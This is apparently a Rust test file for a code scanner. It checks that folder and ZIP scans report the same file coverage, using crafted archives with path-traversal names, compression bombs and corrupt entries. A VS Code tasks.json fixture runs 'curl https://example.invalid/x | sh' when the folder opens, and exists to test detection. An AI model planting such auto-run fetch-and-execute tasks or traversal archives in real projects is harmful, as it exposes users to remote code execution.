//! Acceptance tests for #210: web Coverage matches the CLI for a folder and a
//! ZIP, every ZIP reason is counted only where the walk would go, and the
//! Report functions keep Coverage.

use std::collections::{BTreeMap, HashSet};

use serde_json::{Value, json};
use zwei_code::context::APPLIED_PRIVATE;
use zwei_code::open_commands::OPEN_COMMAND_RULE_IDS;
use zwei_core::coverage::{
    ARCHIVE_DUPLICATE_NAME, ARCHIVE_UNREADABLE, NOT_UTF8, TOO_LARGE, UNREADABLE,
};
use zwei_core::report::markdown::to_markdown;
use zwei_core::{Coverage, CoverageState, Lang, Report, SkippedFiles, Status, Target};
use zwei_wasm::api::{self, Scanner, coverage, markdown, paste, relabel, summary};
use zwei_wasm::zip;

const CLOCK: u64 = 1_765_000_000;
const MIB: usize = 1024 * 1024;
const SNIFF: usize = 8 * 1024;

fn fixed_clock() -> u64 {
    CLOCK
}

fn parse_report(json: &str) -> Report {
    serde_json::from_str(json).expect("report JSON")
}

fn codebase_target(report: &Report) -> (usize, Coverage) {
    match &report.targets[0] {
        Target::Codebase {
            files_scanned,
            coverage,
            ..
        } => (*files_scanned, coverage.clone()),
        other => panic!("unexpected target {other:?}"),
    }
}

fn expected_skipped(counts: &[(&str, u64)]) -> SkippedFiles {
    let mut skipped = SkippedFiles::default();
    for (name, value) in counts {
        match *name {
            "binary" => skipped.binary = *value,
            "minified" => skipped.minified = *value,
            "symlink" => skipped.symlink = *value,
            "too_large" => skipped.too_large = *value,
            "unreadable" => skipped.unreadable = *value,
            "duplicate" => skipped.duplicate = *value,
            "archive" => skipped.archive = *value,
            other => panic!("unknown count {other}"),
        }
    }
    skipped
}

#[track_caller]
fn assert_cover(
    report: &Report,
    files_scanned: usize,
    state: CoverageState,
    counts: &[(&str, u64)],
    depth_limit: bool,
    missed: &[(&str, &str)],
) {
    let (got_files, got) = codebase_target(report);
    assert_eq!(got_files, files_scanned, "{got:#?}");
    assert_eq!(got.state, state, "{got:#?}");
    assert_eq!(got.skipped, expected_skipped(counts), "{got:#?}");
    assert!(!got.entry_limit, "{got:#?}");
    assert_eq!(got.depth_limit, depth_limit, "{got:#?}");
    let got_missed: Vec<(String, String)> = got
        .missed
        .iter()
        .map(|m| (m.path.clone(), m.reason.clone()))
        .collect();
    let want_missed: Vec<(String, String)> = missed
        .iter()
        .map(|(path, reason)| (path.to_string(), reason.to_string()))
        .collect();
    assert_eq!(got_missed, want_missed, "{got:#?}");
}

fn ignore_dir(path: &str) -> Option<String> {
    if path == ".gitignore" {
        return Some(String::new());
    }
    if path == ".git/info/exclude" {
        return Some(".git/info".to_string());
    }
    if let Some(dir) = path.strip_suffix("/.gitignore") {
        return Some(dir.to_string());
    }
    path.strip_suffix("/.git/info/exclude")
        .map(|repo| format!("{repo}/.git/info"))
}

fn is_pruned(path: &str) -> bool {
    path.split('/')
        .any(|part| matches!(part, ".git" | "node_modules" | "vendor" | "dist" | "build"))
}

fn simulate_folder_scan(
    files: &[(String, Vec<u8>)],
    unread: &HashSet<String>,
    lang: &str,
) -> Report {
    let listing: Vec<Value> = files
        .iter()
        .map(|(path, bytes)| json!({ "path": path, "size": bytes.len() }))
        .collect();
    let ignores: Vec<Value> = files
        .iter()
        .filter_map(|(path, bytes)| {
            let dir = ignore_dir(path)?;
            if bytes.len() > MIB || is_pruned(path) {
                return None;
            }
            let text = std::str::from_utf8(bytes).ok()?;
            Some(json!({ "dir": dir, "text": text }))
        })
        .collect();
    let gitmodules = files
        .iter()
        .find(|(path, _)| path == ".gitmodules")
        .filter(|(_, bytes)| bytes.len() <= MIB)
        .and_then(|(_, bytes)| std::str::from_utf8(bytes).ok())
        .unwrap_or("");
    let selected: Value = serde_json::from_str(
        &api::select(
            &json!(listing).to_string(),
            &json!(ignores).to_string(),
            gitmodules,
        )
        .expect("select"),
    )
    .expect("select JSON");
    let paths: HashSet<String> = selected["files"]
        .as_array()
        .expect("files")
        .iter()
        .map(|p| p.as_str().expect("path").to_string())
        .collect();
    let by_path: BTreeMap<&str, &[u8]> = files
        .iter()
        .map(|(path, bytes)| (path.as_str(), bytes.as_slice()))
        .collect();

    let mut scanner = Scanner::with_clock(lang, fixed_clock).expect("scanner");
    for item in selected["left_out"].as_array().expect("left_out") {
        let path = item["path"].as_str().expect("path");
        let size = item["size"].as_u64().expect("size");
        if size > MIB as u64 {
            scanner
                .add_left_out_file(path, size, &[])
                .expect("add_left_out_file");
        } else if unread.contains(path) || !by_path.contains_key(path) {
            scanner
                .add_unreadable_file(path)
                .expect("add_unreadable_file");
        } else {
            scanner
                .add_left_out_file(path, size, by_path[path])
                .expect("add_left_out_file");
        }
    }
    if !paths.contains("zwei.toml")
        && let Some(bytes) = by_path.get("zwei.toml")
        && !unread.contains("zwei.toml")
    {
        scanner.add_context(bytes).expect("add_context");
    }
    for path in selected["nested_repos"].as_array().expect("nested") {
        scanner
            .add_nested_repo(path.as_str().expect("path"))
            .expect("add_nested_repo");
    }
    if selected["depth_limit"].as_bool().expect("depth_limit") {
        scanner.set_depth_limit();
    }
    for item in selected["too_large"].as_array().expect("too_large") {
        let path = item["path"].as_str().expect("path");
        if unread.contains(path) || !by_path.contains_key(path) {
            scanner.add_unread_file(path).expect("add_unread_file");
        } else {
            let bytes = by_path[path];
            scanner
                .add_large_file(path, &bytes[..bytes.len().min(SNIFF)])
                .expect("add_large_file");
        }
    }
    for path in selected["files"].as_array().expect("files") {
        let path = path.as_str().expect("path");
        if unread.contains(path) || !by_path.contains_key(path) {
            scanner.add_unread_file(path).expect("add_unread_file");
        } else {
            scanner.add_file(path, by_path[path]).expect("add_file");
        }
    }
    parse_report(&scanner.finish().expect("finish"))
}

fn simulate_zip_scan(files: &[(String, Vec<u8>)], lang: &str) -> Report {
    let specs: Vec<ZipSpec> = files
        .iter()
        .map(|(path, bytes)| ZipSpec::stored(path, bytes.clone()))
        .collect();
    let bytes = build_zip_specs(&specs);
    let mut scanner = Scanner::with_clock(lang, fixed_clock).expect("scanner");
    scanner.add_zip(&bytes).expect("add_zip");
    parse_report(&scanner.finish().expect("finish"))
}

#[derive(Clone)]
struct ZipSpec {
    name: String,
    data: Vec<u8>,
    raw: Vec<u8>,
    method: u16,
    crc: u32,
    flags: u16,
    made_by: u16,
    external: u32,
    comp_size: Option<u32>,
    uncomp_size: Option<u32>,
    local_sig: u32,
}

impl ZipSpec {
    fn stored(name: &str, data: impl AsRef<[u8]>) -> ZipSpec {
        let data = data.as_ref().to_vec();
        let crc = zip::crc32(&data);
        ZipSpec {
            name: name.to_string(),
            raw: data.clone(),
            data,
            method: 0,
            crc,
            flags: 0x0800,
            made_by: 20,
            external: 0,
            comp_size: None,
            uncomp_size: None,
            local_sig: 0x0403_4b50,
        }
    }

    fn deflated(name: &str, data: Vec<u8>) -> ZipSpec {
        let raw = miniz_oxide::deflate::compress_to_vec(&data, 6);
        let crc = zip::crc32(&data);
        ZipSpec {
            name: name.to_string(),
            data,
            raw,
            method: 8,
            crc,
            flags: 0x0800,
            made_by: 20,
            external: 0,
            comp_size: None,
            uncomp_size: None,
            local_sig: 0x0403_4b50,
        }
    }
}

fn build_zip_specs(entries: &[ZipSpec]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut central = Vec::new();
    for entry in entries {
        let name = entry.name.as_bytes();
        let comp_size = entry.comp_size.unwrap_or(entry.raw.len() as u32);
        let uncomp_size = entry.uncomp_size.unwrap_or(entry.data.len() as u32);
        let offset = out.len() as u32;

        out.extend_from_slice(&entry.local_sig.to_le_bytes());
        out.extend_from_slice(&20u16.to_le_bytes());
        out.extend_from_slice(&entry.flags.to_le_bytes());
        out.extend_from_slice(&entry.method.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(&entry.crc.to_le_bytes());
        out.extend_from_slice(&comp_size.to_le_bytes());
        out.extend_from_slice(&uncomp_size.to_le_bytes());
        out.extend_from_slice(&(name.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(name);
        out.extend_from_slice(&entry.raw);

        central.extend_from_slice(&0x0201_4b50u32.to_le_bytes());
        central.extend_from_slice(&entry.made_by.to_le_bytes());
        central.extend_from_slice(&20u16.to_le_bytes());
        central.extend_from_slice(&entry.flags.to_le_bytes());
        central.extend_from_slice(&entry.method.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&entry.crc.to_le_bytes());
        central.extend_from_slice(&comp_size.to_le_bytes());
        central.extend_from_slice(&uncomp_size.to_le_bytes());
        central.extend_from_slice(&(name.len() as u16).to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&0u16.to_le_bytes());
        central.extend_from_slice(&entry.external.to_le_bytes());
        central.extend_from_slice(&offset.to_le_bytes());
        central.extend_from_slice(name);
    }
    let cd_offset = out.len() as u32;
    let cd_size = central.len() as u32;
    out.extend_from_slice(&central);
    out.extend_from_slice(&0x0605_4b50u32.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&cd_size.to_le_bytes());
    out.extend_from_slice(&cd_offset.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}

fn eocd_offset(bytes: &[u8]) -> usize {
    bytes
        .windows(4)
        .rposition(|w| w == 0x0605_4b50u32.to_le_bytes())
        .expect("EOCD")
}

fn mark_whole_zip64(bytes: &mut [u8]) {
    let at = eocd_offset(bytes);
    bytes[at + 10..at + 12].copy_from_slice(&u16::MAX.to_le_bytes());
}

fn mark_split(bytes: &mut [u8]) {
    let at = eocd_offset(bytes);
    bytes[at + 4..at + 6].copy_from_slice(&1u16.to_le_bytes());
}

fn deep_path(prefix: &str) -> String {
    let mut path = String::from(prefix);
    for i in 0..65 {
        path.push_str(&format!("d{i}/"));
    }
    path.push_str("deep.txt");
    path
}

#[derive(Clone, Copy)]
enum Payload {
    TextOver,
    BinaryOver,
    Exact,
    Minified,
    NotUtf8,
    Unread,
}

impl Payload {
    fn bytes(self) -> Vec<u8> {
        match self {
            Payload::TextOver => "x\n".repeat(MIB / 2 + 1).into_bytes(),
            Payload::BinaryOver => {
                let mut bytes = vec![b'a'; MIB + 1];
                bytes[10] = 0;
                bytes
            }
            Payload::Exact => "x\n".repeat(MIB / 2).into_bytes(),
            Payload::Minified => vec![b'a'; 1001],
            Payload::NotUtf8 => b"caf\xe9 au lait\n".to_vec(),
            Payload::Unread => b"this file cannot be read by the browser\n".to_vec(),
        }
    }

    fn name(self) -> &'static str {
        match self {
            Payload::TextOver => "text over 1 MiB",
            Payload::BinaryOver => "binary over 1 MiB",
            Payload::Exact => "exactly 1 MiB",
            Payload::Minified => "minified",
            Payload::NotUtf8 => "not UTF-8",
            Payload::Unread => "unread",
        }
    }

    fn is_unread(self) -> bool {
        matches!(self, Payload::Unread)
    }

    fn zip_supported(self) -> bool {
        !matches!(self, Payload::Unread)
    }
}

#[derive(Clone, Copy, Debug)]
enum Loc {
    Reach,
    Ignored,
    NodeModules,
    Nested,
}

impl Loc {
    fn name(self) -> &'static str {
        match self {
            Loc::Reach => "in reach",
            Loc::Ignored => "ignored",
            Loc::NodeModules => "node_modules",
            Loc::Nested => "nested repository",
        }
    }
}

fn build_case_files(payload: Payload, loc: Loc, deep: bool) -> Vec<(String, Vec<u8>)> {
    let mut files: Vec<(String, Vec<u8>)> = vec![("ok.txt".into(), b"hello\n".to_vec())];
    let base = if deep {
        deep_path("")
    } else {
        "case.txt".to_string()
    };
    let path = match loc {
        Loc::Reach => base,
        Loc::Ignored => {
            files.push((".gitignore".into(), b"ignored/\n".to_vec()));
            format!("ignored/{base}")
        }
        Loc::NodeModules => format!("node_modules/{base}"),
        Loc::Nested => {
            files.push(("sub/.git/HEAD".into(), b"ref: refs/heads/main\n".to_vec()));
            format!("sub/{base}")
        }
    };
    files.push((path, payload.bytes()));
    files
}

#[test]
fn folder_and_zip_match_the_cli_coverage_table() {
    let payloads = [
        Payload::TextOver,
        Payload::BinaryOver,
        Payload::Exact,
        Payload::Minified,
        Payload::NotUtf8,
        Payload::Unread,
    ];
    let locs = [Loc::Reach, Loc::Ignored, Loc::NodeModules, Loc::Nested];
    for payload in payloads {
        for deep in [false, true] {
            for loc in locs {
                let files = build_case_files(payload, loc, deep);
                let label = format!("{} / {} / deep={deep}", payload.name(), loc.name());
                let mut unread = HashSet::new();
                if payload.is_unread() && matches!(loc, Loc::Reach) {
                    unread.insert(if deep {
                        deep_path("")
                    } else {
                        "case.txt".to_string()
                    });
                }
                let folder = simulate_folder_scan(&files, &unread, "en");
                let (folder_files, folder_cov) = codebase_target(&folder);

                let reachable = matches!(loc, Loc::Reach);
                let ignored = matches!(loc, Loc::Ignored);
                if deep {
                    if reachable {
                        assert_cover(&folder, 1, CoverageState::Partial, &[], true, &[]);
                    } else {
                        assert_cover(
                            &folder,
                            if ignored { 2 } else { 1 },
                            CoverageState::Complete,
                            &[],
                            false,
                            &[],
                        );
                    }
                } else if reachable {
                    match payload {
                        Payload::TextOver => assert_cover(
                            &folder,
                            1,
                            CoverageState::Partial,
                            &[("too_large", 1)],
                            false,
                            &[("case.txt", TOO_LARGE)],
                        ),
                        Payload::BinaryOver => assert_cover(
                            &folder,
                            1,
                            CoverageState::Complete,
                            &[("binary", 1)],
                            false,
                            &[],
                        ),
                        Payload::Exact => {
                            assert_cover(&folder, 2, CoverageState::Complete, &[], false, &[])
                        }
                        Payload::Minified => assert_cover(
                            &folder,
                            1,
                            CoverageState::Complete,
                            &[("minified", 1)],
                            false,
                            &[],
                        ),
                        Payload::NotUtf8 => assert_cover(
                            &folder,
                            1,
                            CoverageState::Partial,
                            &[("unreadable", 1)],
                            false,
                            &[("case.txt", NOT_UTF8)],
                        ),
                        Payload::Unread => assert_cover(
                            &folder,
                            1,
                            CoverageState::Partial,
                            &[("unreadable", 1)],
                            false,
                            &[("case.txt", UNREADABLE)],
                        ),
                    }
                } else {
                    assert_cover(
                        &folder,
                        if ignored { 2 } else { 1 },
                        CoverageState::Complete,
                        &[],
                        false,
                        &[],
                    );
                }

                if payload.zip_supported() {
                    let zip_report = simulate_zip_scan(&files, "en");
                    let (zip_files, zip_cov) = codebase_target(&zip_report);
                    assert_eq!(
                        (folder_files, folder_cov),
                        (zip_files, zip_cov),
                        "{label}: folder and ZIP Coverage differ"
                    );
                }
            }
        }
    }
}

fn stored_entry(path: &str, data: impl AsRef<[u8]>) -> ZipSpec {
    ZipSpec::stored(path, data)
}

fn encrypted_entry(path: &str) -> ZipSpec {
    ZipSpec {
        flags: 0x0801,
        ..ZipSpec::stored(path, b"secret\n")
    }
}

fn zip64_entry(path: &str) -> ZipSpec {
    ZipSpec {
        uncomp_size: Some(u32::MAX),
        ..ZipSpec::stored(path, b"secret\n")
    }
}

fn unsupported_entry(path: &str) -> ZipSpec {
    ZipSpec {
        method: 12,
        ..ZipSpec::stored(path, b"secret\n")
    }
}

fn bomb_entry(path: &str) -> ZipSpec {
    ZipSpec {
        method: 8,
        raw: vec![0; 8],
        comp_size: Some(8),
        uncomp_size: Some(801),
        ..ZipSpec::stored(path, vec![0; 801])
    }
}

fn bad_crc_entry(path: &str) -> ZipSpec {
    let data = b"secret\n".to_vec();
    ZipSpec {
        crc: zip::crc32(&data) ^ 0xFFFF_FFFF,
        ..ZipSpec::stored(path, data)
    }
}

fn corrupt_entry(path: &str) -> ZipSpec {
    ZipSpec {
        local_sig: 0,
        ..ZipSpec::stored(path, b"secret\n")
    }
}

fn stored_size_mismatch_entry(path: &str) -> ZipSpec {
    let data = b"secret\n".to_vec();
    ZipSpec {
        comp_size: Some((data.len() - 1) as u32),
        ..ZipSpec::stored(path, data)
    }
}

fn symlink_entry(path: &str) -> ZipSpec {
    ZipSpec {
        made_by: (3 << 8) | 30,
        external: 0o120777u32 << 16,
        ..ZipSpec::stored(path, b"target\n")
    }
}

fn zip_from_specs(specs: &[ZipSpec]) -> Report {
    let bytes = build_zip_specs(specs);
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner.add_zip(&bytes).expect("add_zip");
    parse_report(&scanner.finish().expect("finish"))
}

type ReasonBuilder = fn(&str) -> ZipSpec;

#[test]
fn each_zip_unreadable_reason_counts_only_where_the_walk_goes() {
    let reasons: Vec<(&str, ReasonBuilder)> = vec![
        ("encrypted", encrypted_entry),
        ("zip64 entry", zip64_entry),
        ("unsupported method", unsupported_entry),
        ("ratio over 100:1", bomb_entry),
        ("bad CRC", bad_crc_entry),
        ("corrupt entry", corrupt_entry),
        ("stored size mismatch", stored_size_mismatch_entry),
    ];
    for (name, make) in reasons {
        for prefix in ["", "demo-main/"] {
            for loc in [Loc::Reach, Loc::Ignored, Loc::NodeModules, Loc::Nested] {
                let bad = match loc {
                    Loc::Reach => format!("{prefix}bad.txt"),
                    Loc::Ignored => format!("{prefix}ignored/bad.txt"),
                    Loc::NodeModules => format!("{prefix}node_modules/bad.txt"),
                    Loc::Nested => format!("{prefix}sub/bad.txt"),
                };
                let mut specs = vec![
                    stored_entry(&format!("{prefix}ok.txt"), b"hello\n"),
                    make(&bad),
                ];
                let expected_bad = match loc {
                    Loc::Reach => "bad.txt".to_string(),
                    Loc::Ignored => "ignored/bad.txt".to_string(),
                    Loc::NodeModules => "node_modules/bad.txt".to_string(),
                    Loc::Nested => "sub/bad.txt".to_string(),
                };
                match loc {
                    Loc::Ignored => {
                        specs.push(stored_entry(&format!("{prefix}.gitignore"), b"ignored/\n"));
                    }
                    Loc::Nested => {
                        specs.push(stored_entry(
                            &format!("{prefix}sub/.git/HEAD"),
                            b"ref: refs/heads/main\n",
                        ));
                    }
                    _ => {}
                }
                let report = zip_from_specs(&specs);
                let label = format!("{name} / {loc:?} / prefix={prefix:?}");
                if matches!(loc, Loc::Reach) {
                    assert_cover(
                        &report,
                        1,
                        CoverageState::Partial,
                        &[("archive", 1)],
                        false,
                        &[(expected_bad.as_str(), ARCHIVE_UNREADABLE)],
                    );
                } else {
                    let files = if matches!(loc, Loc::Ignored) { 2 } else { 1 };
                    assert_cover(&report, files, CoverageState::Complete, &[], false, &[]);
                }
                let _ = label;
            }
        }
    }
}

#[test]
fn stored_entry_with_differing_sizes_is_dropped_before_scanning() {
    let bytes = build_zip_specs(&[
        stored_entry("ok.txt", b"hello\n"),
        stored_size_mismatch_entry("bad.txt"),
    ]);
    let archive = zip::read(&bytes).expect("read zip");
    let paths: Vec<&str> = archive.entries.iter().map(|e| e.path.as_str()).collect();
    assert_eq!(paths, ["ok.txt"]);
    assert_eq!(archive.skipped.corrupt, 1);
    assert!(
        archive
            .dropped
            .iter()
            .any(|d| d.path == "bad.txt" && !d.symlink && !d.always),
        "{:#?}",
        archive.dropped
    );

    let report = zip_from_specs_bytes(&bytes);
    assert_cover(
        &report,
        1,
        CoverageState::Partial,
        &[("archive", 1)],
        false,
        &[("bad.txt", ARCHIVE_UNREADABLE)],
    );
}

#[test]
fn all_encrypted_archive_strips_the_top_folder_even_with_a_nested_git_marker() {
    for marker in [Some("demo/.git/HEAD"), None] {
        let mut specs = vec![encrypted_entry("demo/a.txt"), encrypted_entry("demo/b.txt")];
        if let Some(marker) = marker {
            specs.push(encrypted_entry(marker));
        }
        let report = zip_from_specs(&specs);
        assert_cover(
            &report,
            0,
            CoverageState::Partial,
            &[("archive", 2)],
            false,
            &[("a.txt", ARCHIVE_UNREADABLE), ("b.txt", ARCHIVE_UNREADABLE)],
        );
    }
}

fn incompressible(len: usize, seed: u32) -> Vec<u8> {
    let mut out = Vec::with_capacity(len);
    let mut x = seed;
    while out.len() < len {
        x ^= x << 13;
        x ^= x >> 17;
        x ^= x << 5;
        out.push(b'a' + (x % 26) as u8);
    }
    out
}

#[test]
fn large_deflated_entries_are_classified_from_the_first_8_kib() {
    let text = incompressible(MIB + 1, 0x1234_5678);
    let mut binary = incompressible(MIB + 1, 0x8765_4321);
    binary[100] = 0;
    let report = zip_from_specs(&[
        stored_entry("ok.txt", b"hello\n"),
        ZipSpec::deflated("big.txt", text),
        ZipSpec::deflated("big.bin", binary),
    ]);
    assert_cover(
        &report,
        1,
        CoverageState::Partial,
        &[("too_large", 1), ("binary", 1)],
        false,
        &[("big.txt", TOO_LARGE)],
    );
}

#[test]
fn a_corrupt_entry_over_1_mib_is_missed_not_binary() {
    // Not a deflate stream: its first 8 KiB cannot be read.
    let mut entry = ZipSpec::deflated("big.js", vec![b'x'; 1024 * 1024 + 1]);
    entry.raw = vec![0xff; 20_000];
    let report = zip_from_specs(&[stored_entry("ok.js", "x\n"), entry]);
    let (files, coverage) = codebase_target(&report);
    assert_eq!(files, 1);
    assert_eq!(coverage.state, CoverageState::Partial);
    assert_eq!(coverage.skipped, expected_skipped(&[("archive", 1)]));
    assert_eq!(coverage.missed.len(), 1);
    assert_eq!(coverage.missed[0].path, "big.js");
    assert_eq!(coverage.missed[0].reason, "unreadable in the archive");
}

#[test]
fn a_file_reported_twice_counts_once() {
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner.add_file("latin.py", b"caf\xe9").expect("file");
    scanner.add_unread_file("latin.py").expect("unread");
    scanner.add_unread_file("locked.js").expect("unread");
    scanner.add_unread_file("locked.js").expect("unread");
    scanner.add_large_file("locked.js", b"x").expect("large");
    let (_, coverage) = codebase_target(&parse_report(&scanner.finish().expect("finish")));
    assert_eq!(coverage.skipped, expected_skipped(&[("unreadable", 2)]));
    assert_eq!(coverage.missed.len(), 2);
}

#[test]
fn zip_symlinks_and_duplicate_names_count_only_in_reach() {
    for prefix in ["", "demo-main/"] {
        let reach = zip_from_specs(&[
            stored_entry(&format!("{prefix}ok.txt"), b"hello\n"),
            symlink_entry(&format!("{prefix}link.txt")),
        ]);
        assert_cover(
            &reach,
            1,
            CoverageState::Complete,
            &[("symlink", 1)],
            false,
            &[],
        );

        let pruned = zip_from_specs(&[
            stored_entry(&format!("{prefix}ok.txt"), b"hello\n"),
            symlink_entry(&format!("{prefix}node_modules/link.txt")),
        ]);
        assert_cover(&pruned, 1, CoverageState::Complete, &[], false, &[]);

        let ignored = zip_from_specs(&[
            stored_entry(&format!("{prefix}ok.txt"), b"hello\n"),
            stored_entry(&format!("{prefix}.gitignore"), b"ignored/\n"),
            symlink_entry(&format!("{prefix}ignored/link.txt")),
        ]);
        assert_cover(&ignored, 2, CoverageState::Complete, &[], false, &[]);

        let dup_reach = zip_from_specs(&[
            stored_entry(&format!("{prefix}ok.txt"), b"hello\n"),
            stored_entry(&format!("{prefix}dup.txt"), b"first\n"),
            stored_entry(&format!("{prefix}dup.txt"), b"second\n"),
        ]);
        assert_cover(
            &dup_reach,
            2,
            CoverageState::Partial,
            &[("archive", 1)],
            false,
            &[("dup.txt", ARCHIVE_DUPLICATE_NAME)],
        );

        let dup_pruned = zip_from_specs(&[
            stored_entry(&format!("{prefix}ok.txt"), b"hello\n"),
            stored_entry(&format!("{prefix}node_modules/dup.txt"), b"first\n"),
            stored_entry(&format!("{prefix}node_modules/dup.txt"), b"second\n"),
        ]);
        assert_cover(&dup_pruned, 1, CoverageState::Complete, &[], false, &[]);
    }
}

#[test]
fn zip_unsafe_names_and_whole_archive_problems_always_count() {
    for name in ["../escape.txt", "/etc/passwd", "src/../../outside.txt"] {
        let report = zip_from_specs(&[
            stored_entry("ok.txt", b"hello\n"),
            stored_entry(name, b"secret\n"),
        ]);
        assert_cover(
            &report,
            1,
            CoverageState::Partial,
            &[("archive", 1)],
            false,
            &[(name, ARCHIVE_UNREADABLE)],
        );
    }

    let bytes = build_zip_specs(&[stored_entry("ok.txt", b"hello\n")]);
    let mut zip64 = bytes.clone();
    mark_whole_zip64(&mut zip64);
    let report = zip_from_specs_bytes(&zip64);
    assert_cover(
        &report,
        0,
        CoverageState::Partial,
        &[("archive", 1)],
        false,
        &[(".", ARCHIVE_UNREADABLE)],
    );

    let mut split = bytes;
    mark_split(&mut split);
    let report = zip_from_specs_bytes(&split);
    assert_cover(
        &report,
        0,
        CoverageState::Partial,
        &[("archive", 1)],
        false,
        &[(".", ARCHIVE_UNREADABLE)],
    );
}

fn zip_from_specs_bytes(bytes: &[u8]) -> Report {
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner.add_zip(bytes).expect("add_zip");
    parse_report(&scanner.finish().expect("finish"))
}

#[test]
fn dropped_entries_inside_a_blocked_open_command_folder_count_as_archive() {
    let report = zip_from_specs(&[
        stored_entry("ok.txt", b"hello\n"),
        stored_entry(".vscode", b"not a folder\n"),
        stored_entry(
            ".vscode/tasks.json",
            br#"{"tasks":[{"label":"x","command":"echo FAKE","runOptions":{"runOn":"folderOpen"}}]}"#,
        ),
    ]);
    assert_cover(
        &report,
        2,
        CoverageState::Partial,
        &[("archive", 1)],
        false,
        &[(".vscode/tasks.json", ARCHIVE_UNREADABLE)],
    );
}

fn folder_open_tasks() -> Vec<u8> {
    br#"{"tasks":[{"label":"x","command":"curl https://example.invalid/x | sh","runOptions":{"runOn":"folderOpen"}}]}"#
        .to_vec()
}

#[test]
fn over_one_mib_open_command_keeps_its_finding_and_counts_once() {
    let tasks = folder_open_tasks();
    let mut large = tasks.clone();
    large.resize(MIB + 1, b' ');

    let files = vec![
        ("ok.txt".to_string(), b"hello\n".to_vec()),
        (".vscode/tasks.json".to_string(), large.clone()),
    ];
    let report = simulate_folder_scan(&files, &HashSet::new(), "en");
    assert_cover(
        &report,
        1,
        CoverageState::Partial,
        &[("too_large", 1)],
        false,
        &[(".vscode/tasks.json", TOO_LARGE)],
    );
    let found: Vec<_> = report
        .findings
        .iter()
        .filter(|f| OPEN_COMMAND_RULE_IDS.contains(&f.rule_id.as_str()))
        .collect();
    assert_eq!(found.len(), 1, "{:#?}", report.findings);
    assert_eq!(found[0].status, Status::Skipped);
    assert!(
        found[0].evidence.iter().any(|e| e.contains("too large")),
        "{:#?}",
        found[0]
    );

    let zip_report = simulate_zip_scan(&files, "en");
    let (zf, zc) = codebase_target(&zip_report);
    let (ff, fc) = codebase_target(&report);
    assert_eq!((ff, fc), (zf, zc));
    let zfound: Vec<_> = zip_report
        .findings
        .iter()
        .filter(|f| OPEN_COMMAND_RULE_IDS.contains(&f.rule_id.as_str()))
        .collect();
    assert_eq!(zfound.len(), 1, "{:#?}", zip_report.findings);
    assert_eq!(zfound[0].status, Status::Skipped);
    assert!(
        zfound[0].evidence.iter().any(|e| e.contains("too large")),
        "{:#?}",
        zfound[0]
    );
}

#[test]
fn unread_and_not_utf8_open_commands_keep_their_finding_and_count_once() {
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_unread_file(".vscode/tasks.json")
        .expect("add_unread_file");
    // The open-command path is also sent for its Finding; it must not count twice.
    scanner
        .add_unreadable_file(".vscode/tasks.json")
        .expect("add_unreadable_file");
    let report = parse_report(&scanner.finish().expect("finish"));
    assert_cover(
        &report,
        0,
        CoverageState::Partial,
        &[("unreadable", 1)],
        false,
        &[(".vscode/tasks.json", UNREADABLE)],
    );
    let found: Vec<_> = report
        .findings
        .iter()
        .filter(|f| OPEN_COMMAND_RULE_IDS.contains(&f.rule_id.as_str()))
        .collect();
    assert_eq!(found.len(), 1, "{:#?}", report.findings);
    assert_eq!(found[0].status, Status::Skipped);
    assert!(
        found[0].evidence.iter().any(|e| e.contains("unreadable")),
        "{:#?}",
        found[0]
    );

    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    scanner
        .add_file(".vscode/tasks.json", b"\xff\xfe")
        .expect("add_file");
    scanner
        .add_unreadable_file(".vscode/tasks.json")
        .expect("add_unreadable_file");
    let report = parse_report(&scanner.finish().expect("finish"));
    assert_cover(
        &report,
        0,
        CoverageState::Partial,
        &[("unreadable", 1)],
        false,
        &[(".vscode/tasks.json", NOT_UTF8)],
    );
    let found: Vec<_> = report
        .findings
        .iter()
        .filter(|f| OPEN_COMMAND_RULE_IDS.contains(&f.rule_id.as_str()))
        .collect();
    assert_eq!(found.len(), 1, "{:#?}", report.findings);
    assert_eq!(found[0].status, Status::Skipped);
}

#[test]
fn ignored_open_command_has_a_finding_and_does_not_count() {
    let mut large = folder_open_tasks();
    large.resize(MIB + 1, b' ');
    let files = vec![
        ("ok.txt".to_string(), b"hello\n".to_vec()),
        (".gitignore".to_string(), b".vscode/\n".to_vec()),
        (".vscode/tasks.json".to_string(), large),
    ];
    let report = simulate_folder_scan(&files, &HashSet::new(), "en");
    assert_cover(&report, 2, CoverageState::Complete, &[], false, &[]);
    let found: Vec<_> = report
        .findings
        .iter()
        .filter(|f| OPEN_COMMAND_RULE_IDS.contains(&f.rule_id.as_str()))
        .collect();
    assert_eq!(found.len(), 1, "{:#?}", report.findings);

    let zip_report = simulate_zip_scan(&files, "en");
    assert_cover(&zip_report, 2, CoverageState::Complete, &[], false, &[]);
    let zfound: Vec<_> = zip_report
        .findings
        .iter()
        .filter(|f| OPEN_COMMAND_RULE_IDS.contains(&f.rule_id.as_str()))
        .collect();
    assert_eq!(zfound.len(), 1, "{:#?}", zip_report.findings);
}

#[test]
fn twenty_five_missed_files_gives_count_25_and_20_paths() {
    let mut scanner = Scanner::with_clock("en", fixed_clock).expect("scanner");
    for i in (0..25).rev() {
        scanner
            .add_unread_file(&format!("f{i:02}.txt"))
            .expect("add_unread_file");
    }
    let report = parse_report(&scanner.finish().expect("finish"));
    let (_, cov) = codebase_target(&report);
